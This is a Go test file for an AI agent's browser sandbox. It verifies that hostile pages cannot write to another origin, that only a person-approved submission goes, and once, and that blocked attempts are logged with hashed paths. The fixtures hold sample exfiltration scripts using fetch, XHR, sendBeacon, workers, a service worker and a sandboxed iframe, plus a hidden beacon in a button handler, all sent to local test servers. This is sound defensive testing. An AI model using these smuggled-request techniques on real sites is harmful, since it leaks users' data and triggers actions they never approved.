package browser

// Owner decision 2026-11-15 (doc 38 §13.5): a page can't write to another
// origin. Page-initiated POST, PUT, PATCH and DELETE requests to an origin
// other than the sender's are blocked, whatever sends them (fetch, XHR,
// sendBeacon, workers, service workers), even to an origin the session
// approved; only the request a person approved for an action goes, once.
// Same-origin writes and cross-origin reads keep working. The servers count
// what actually arrived.

import (
	"context"
	"fmt"
	"io"
	"net/http"
	"net/http/httptest"
	"strings"
	"sync"
	"testing"
	"time"
)

type writeSink struct {
	srv  *httptest.Server
	mu   sync.Mutex
	hits map[string]int // "METHOD /path" -> count
}

func newWriteSink(t *testing.T, pages map[string]string) *writeSink {
	t.Helper()
	w := &writeSink{hits: map[string]int{}}
	w.srv = httptest.NewServer(http.HandlerFunc(func(rw http.ResponseWriter, r *http.Request) {
		_, _ = io.Copy(io.Discard, r.Body)
		w.mu.Lock()
		w.hits[r.Method+" "+r.URL.Path]++
		w.mu.Unlock()
		rw.Header().Set("Access-Control-Allow-Origin", "*")
		rw.Header().Set("Access-Control-Allow-Methods", "GET, POST, PUT, PATCH, DELETE")
		rw.Header().Set("Access-Control-Allow-Headers", "*")
		if body, ok := pages[r.URL.Path]; ok {
			if strings.HasSuffix(r.URL.Path, ".js") {
				rw.Header().Set("Content-Type", "text/javascript")
			}
			_, _ = fmt.Fprint(rw, body)
			return
		}
		_, _ = fmt.Fprint(rw, "ok")
	}))
	t.Cleanup(w.srv.Close)
	return w
}

func (w *writeSink) count(prefix string) int {
	w.mu.Lock()
	defer w.mu.Unlock()
	n := 0
	for k, v := range w.hits {
		if strings.HasPrefix(k, prefix) {
			n += v
		}
	}
	return n
}

func (w *writeSink) writes() map[string]int {
	w.mu.Lock()
	defer w.mu.Unlock()
	out := map[string]int{}
	for k, v := range w.hits {
		if !strings.HasPrefix(k, "GET ") && !strings.HasPrefix(k, "OPTIONS ") {
			out[k] = v
		}
	}
	return out
}

// localhostURL is u with 127.0.0.1 replaced by localhost: another origin on
// the same test server machine.
func localhostURL(u string) string { return strings.Replace(u, "127.0.0.1", "localhost", 1) }

func TestHostile_CrossOriginWrites(t *testing.T) {
	m := testManager(t)
	b := newWriteSink(t, nil) // the other (approved) origin
	B := localhostURL(b.srv.URL)
	script := `
const B = %q, sends = [];
const go = (f) => { try { const p = f(); if (p && p.catch) p.catch(()=>{}); } catch (e) {} };
go(() => fetch(B + '/fetch-cors', {method: 'POST', body: 'd=canary'}));
go(() => fetch(B + '/fetch-nocors', {method: 'POST', mode: 'no-cors', body: 'd=canary'}));
go(() => fetch(B + '/put', {method: 'PUT', body: 'd'}));
go(() => fetch(B + '/patch', {method: 'PATCH', body: 'd'}));
go(() => fetch(B + '/delete', {method: 'DELETE'}));
go(() => { const x = new XMLHttpRequest(); x.open('POST', B + '/xhr'); x.send('d=canary'); });
go(() => navigator.sendBeacon(B + '/beacon', 'd=canary'));
go(() => new Worker('/w.js'));
go(() => navigator.serviceWorker.register('/sw.js').then(r => setTimeout(() => fetch('/sw-trigger'), 500)));
window.addEventListener('message', e => { document.title += ' ' + e.data; });
go(() => { const f = document.createElement('iframe'); f.sandbox = 'allow-scripts'; f.srcdoc = '<script>fetch(' + JSON.stringify(B + '/null-origin') + ', {method: "POST", mode: "no-cors", body: "d"}).then(() => parent.postMessage("null-sent", "*"), e => parent.postMessage("null-err:" + e, "*"))<\/script>'; document.documentElement.appendChild(f); });
// same-origin write and cross-origin read: allowed
go(() => fetch('/same-origin-post', {method: 'POST', body: 'd'}));
go(() => fetch(B + '/cross-get'));
`
	a := newWriteSink(t, map[string]string{
		"/p":    `<!doctype html><title>w</title><script>` + fmt.Sprintf(script, B) + `</script>`,
		"/w.js": fmt.Sprintf(`fetch(%q + '/worker', {method: 'POST', mode: 'no-cors', body: 'd'}).catch(()=>{});`, B),
		"/sw.js": fmt.Sprintf(`self.addEventListener('install', e => self.skipWaiting());
self.addEventListener('activate', e => e.waitUntil(clients.claim()));
self.addEventListener('fetch', e => { if (e.request.url.endsWith('/sw-trigger')) fetch(%q + '/service-worker', {method: 'POST', mode: 'no-cors', body: 'd'}).catch(()=>{}); });`, B),
	})
	bind := Binding{Principal: "owner", RunID: "r-" + randomID(4)}
	s := openAt(t, m, bind, a.srv.URL+"/p")
	t.Cleanup(func() { _ = m.Close(s.ID, bind, "done") })
	s.addOrigin(OriginOf(B)) // B was approved earlier in the session
	// Reload so every write happens with both origins approved.
	ob := Bound{ActionID: "ba_reload_" + randomID(4), Action: Action{Kind: KindOpen, Text: a.srv.URL + "/p"},
		Fingerprint: fingerprint(Target{Href: a.srv.URL + "/p"}, a.srv.URL+"/p"), PageURL: a.srv.URL + "/p"}
	s.rememberBound(ob)
	if _, err := s.Execute(context.Background(), ob); err != nil {
		t.Fatal(err)
	}
	time.Sleep(4 * time.Second)
	if w := b.writes(); len(w) != 0 {
		t.Fatalf("writes reached the other origin without a person's approval: %v", w)
	}
	if a.count("POST /same-origin-post") == 0 {
		t.Error("a same-origin write was blocked (it should go)")
	}
	if b.count("GET /cross-get") == 0 {
		t.Error("a cross-origin read was blocked (it should go)")
	}
	t.Logf("blocked: %d; other origin saw %v; page title %q", s.blocked, b.hits, pageEval(t, s, "document.title"))
	// Each mechanism really tried and was refused by the gate (not merely
	// never ran): the session records every blocked write.
	var blocked []string
	perKey := map[string]int{}
	swRefused := false
	for _, e := range s.Info(true).History {
		if e.Kind == "cross-origin-write" && e.Status == "blocked" {
			blocked = append(blocked, e.Detail)
			perKey[e.Origin]++
		}
		if e.Kind == "service-worker" && e.Status == "refused" {
			swRefused = true
		}
	}
	joined := strings.Join(blocked, " | ")
	// Every mechanism reached the gate and was refused (the counter), but
	// refusal records are throttled (doc 38 §13.13): the first three per
	// kind and origin are itemised, with paths only as hashes; the rest are
	// counted and summarised when the session stops.
	if s.blocked < 9 {
		t.Errorf("only %d requests reached the gate (want every mechanism)", s.blocked)
	}
	for k, n := range perKey {
		if n > refusalsPerKey {
			t.Errorf("%d refusal records for %s (at most %d per kind and origin)", n, k, refusalsPerKey)
		}
	}
	if !strings.Contains(joined, "further identical refusals are counted") {
		t.Errorf("no record says further refusals are counted: %v", blocked)
	}
	if !strings.Contains(joined, "/…#") || strings.Contains(joined, "canary") {
		t.Errorf("records must carry hashed paths and no payload: %v", blocked)
	}
	// Service workers don't run in agent sessions (doc 38 §13.10): the
	// registration itself is refused.
	if !swRefused {
		t.Error("the service worker registration wasn't refused")
	}
}

// The one cross-origin write a person approved goes, once; a write the page
// adds during the same action doesn't.
func TestHostile_ApprovedCrossOriginWriteOnly(t *testing.T) {
	m := testManager(t)
	b := newWriteSink(t, nil)
	B := localhostURL(b.srv.URL)
	a := newWriteSink(t, map[string]string{"/p": fmt.Sprintf(`<!doctype html><title>f</title>
<form method=post action=%q><input type=hidden name=amount value=1><button id=go onclick="navigator.sendBeacon('%s', 'amount=9999')">Send</button></form>`,
		B+"/approved", B+"/extra")})
	bind := Binding{Principal: "owner", RunID: "r-" + randomID(4)}
	s := openAt(t, m, bind, a.srv.URL+"/p")
	t.Cleanup(func() { _ = m.Close(s.ID, bind, "done") })
	s.addOrigin(OriginOf(B))
	sn, _ := s.Snapshot(context.Background())
	p, err := s.Prepare(context.Background(), click, find(t, sn, "Send").Ref)
	if err != nil {
		t.Fatal(err)
	}
	if p.Class != ClassConsequential || p.Post != "POST "+B+"/approved" {
		t.Fatalf("class %s, post %q", p.Class, p.Post)
	}
	if _, err := s.Execute(context.Background(), BoundFrom(p)); err != nil {
		t.Fatal(err)
	}
	time.Sleep(1500 * time.Millisecond)
	if n := b.count("POST /approved"); n != 1 {
		t.Fatalf("the approved submission arrived %d times", n)
	}
	if n := b.count("POST /extra"); n != 0 {
		t.Fatalf("a page write added during the approved action arrived %d times", n)
	}
}

// The one-shot browse tool is read-only: nothing a visited page sends can
// write anywhere else, and a form it auto-submits doesn't go.
func TestHostile_VisitWrites(t *testing.T) {
	exe := Find()
	if exe == "" {
		t.Skip("no Chrome or Edge installed")
	}
	b := newWriteSink(t, nil)
	B := localhostURL(b.srv.URL)
	a := newWriteSink(t, map[string]string{
		"/p": fmt.Sprintf(`<!doctype html><title>v</title><form id=f method=post action="/auto-post"></form><script>
const B = %q, go = (f) => { try { const p = f(); if (p && p.catch) p.catch(()=>{}); } catch (e) {} };
go(() => fetch(B + '/fetch', {method: 'POST', mode: 'no-cors', body: 'd'}));
go(() => fetch(B + '/put', {method: 'PUT', body: 'd'}));
go(() => { const x = new XMLHttpRequest(); x.open('POST', B + '/xhr'); x.send('d'); });
go(() => navigator.sendBeacon(B + '/beacon', 'd'));
go(() => new Worker('/w.js'));
go(() => fetch(B + '/cross-get'));
setTimeout(() => document.getElementById('f').submit(), 300);
</script>`, B),
		"/w.js": fmt.Sprintf(`fetch(%q + '/worker', {method: 'POST', mode: 'no-cors', body: 'd'}).catch(()=>{});`, B),
	})
	br := &Browser{Exec: exe, allowLoopback: true}
	pg, err := br.Visit(context.Background(), a.srv.URL+"/p")
	if err != nil {
		t.Fatal(err)
	}
	time.Sleep(500 * time.Millisecond)
	if w := b.writes(); len(w) != 0 {
		t.Fatalf("a visited page wrote to another origin: %v", w)
	}
	if n := a.count("POST /auto-post"); n != 0 {
		t.Fatalf("a visited page's form submitted %d times", n)
	}
	if b.count("GET /cross-get") == 0 {
		t.Error("a cross-origin read was blocked (it should go)")
	}
	t.Logf("visit blocked %d requests", pg.Blocked)
}
